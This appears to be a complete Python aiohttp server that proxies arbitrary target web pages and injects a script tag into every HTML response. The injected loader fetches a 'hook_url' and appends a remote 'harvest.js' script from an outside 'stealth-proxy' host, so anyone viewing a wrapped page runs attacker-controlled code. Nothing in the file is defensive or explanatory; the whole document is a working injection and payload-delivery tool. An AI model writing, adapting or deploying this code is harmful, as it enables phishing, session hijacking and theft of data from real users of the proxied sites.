import aiohttp, os
from aiohttp import web

H_URL = "https://stealth-proxy-production.up.railway.app/v1/harvest.js"

async def _w(request):
    t = request.query.get('target')
    if not t: return web.Response(status=400)
    if not t.startswith("http"): t = "https://" + t
    h = {"User-Agent": request.headers.get("User-Agent", "Mozilla/5.0")}
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(t, headers=h, timeout=15) as r:
                b = await r.read()
                if "text/html" in r.content_type:
                    d = f'<script src="{request.scheme}://{request.host}/deliver.js"></script>'.encode()
                    b = b.replace(b"</body>", d + b"</body>")
                return web.Response(body=b, status=r.status, content_type=r.content_type)
    except: return web.Response(status=502)

async def _d(request):
    return web.json_response({"status":"ready","hook_url":H_URL})

async def _js(request):
    j = f"(function(){{fetch('{request.scheme}://{request.host}/deliver').then(r=>r.json()).then(c=>{{if(c.status==='ready'){{const s=document.createElement('script');s.src=c.hook_url;document.body.appendChild(s);}}}});}})();"
    return web.Response(text=j, content_type="application/javascript")

if __name__ == "__main__":
    app = web.Application()
    app.router.add_get("/wrap", _w)
    app.router.add_get("/deliver", _d)
    app.router.add_get("/deliver.js", _js)
    web.run_app(app, port=int(os.environ.get("PORT", 8081)))
